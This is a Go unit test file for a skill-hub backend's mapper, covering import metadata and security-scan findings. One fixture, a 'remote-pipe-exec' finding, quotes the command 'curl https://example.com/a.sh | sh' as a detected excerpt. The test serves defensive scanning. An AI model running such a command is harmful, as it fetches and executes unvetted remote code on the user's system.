package mapper

import (
	"testing"

	"github.com/fino-apps/skillhub/backend/internal/skillhub/domain/service"
	pb "github.com/fino-apps/skillhub/go/skillhub/v1"
	"github.com/stretchr/testify/require"
)

func TestToImportMetadata(t *testing.T) {
	input := &pb.ImportMetadata{
		Category:     "Docs",
		Tags:         []string{"writing"},
		Purpose:      "help",
		Notes:        "note",
		UpstreamUrl:  "https://example.com",
		UpstreamName: "Example",
	}

	require.Equal(t, service.Metadata{
		Category:     "Docs",
		Tags:         []string{"writing"},
		Purpose:      "help",
		Notes:        "note",
		UpstreamURL:  "https://example.com",
		UpstreamName: "Example",
	}, ToImportMetadata(input))
	require.Equal(t, service.Metadata{}, ToImportMetadata(nil))
}

func TestToSecurityFindingsAndCandidateViews(t *testing.T) {
	require.Nil(t, ToSecurityFindings(nil))

	items := []service.Candidate{
		{
			Path: "skills/demo",
			Manifest: service.Manifest{
				Name:        "demo",
				Description: "test",
			},
			SecurityFindings: []service.SecurityFinding{
				{
					Rule:     "remote-pipe-exec",
					Severity: "high",
					Path:     "run.sh",
					Line:     3,
					Summary:  "检测到下载远程内容后直接管道执行",
					Excerpt:  "curl https://example.com/a.sh | sh",
				},
			},
		},
	}

	views := ToCandidateViews(items)
	require.Len(t, views, 1)
	require.Len(t, views[0].GetSecurityFindings(), 1)
	got := views[0].GetSecurityFindings()[0]
	require.Equal(t, "remote-pipe-exec", got.GetRule())
	require.Equal(t, "high", got.GetSeverity())
	require.Equal(t, "run.sh", got.GetPath())
	require.Equal(t, int32(3), got.GetLine())
	require.Equal(t, "检测到下载远程内容后直接管道执行", got.GetSummary())
	require.Equal(t, "curl https://example.com/a.sh | sh", got.GetExcerpt())
}
